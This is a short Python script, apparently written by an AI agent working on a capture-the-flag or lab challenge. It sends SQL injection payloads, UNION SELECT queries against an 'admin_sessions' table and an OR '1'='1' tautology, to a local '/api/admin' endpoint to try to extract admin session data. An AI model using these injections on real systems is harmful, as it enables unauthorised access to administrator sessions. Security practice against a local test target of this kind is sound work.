import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# The admin endpoint response is always the same HTML - the SQL injection might 
# be on a different query path. Let me try to get admin_sessions data differently
# The query console says it returns raw query result as plain text
# Let me try simpler queries

tests = [
    # Try just selecting from admin_sessions
    ("1' UNION SELECT 'a'--", "simple-union"),
    # Try selecting one column
    ("1' UNION SELECT slot1 FROM admin_sessions--", "admin-slot1"),
    # Try with concatenation
    ("1' UNION SELECT (SELECT slot1 FROM admin_sessions LIMIT 1)--", "admin-slot1-sub"),
    # Try to see if errors show
    ("1' OR '1'='1", "or-true"),
    ("1", "just-1"),
]

for t, desc in tests:
    url = f"{base}/api/admin?token_id={quote(t)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        # Check if different from the standard HTML
        if 'awaiting verification' in body:
            print(f"[{desc:25s}] Still awaiting verification (no SQL result)")
        else:
            print(f"[{desc:25s}] DIFFERENT! body={body!r}")
    except Exception as e:
        print(f"[{desc:25s}] ERROR: {e}")

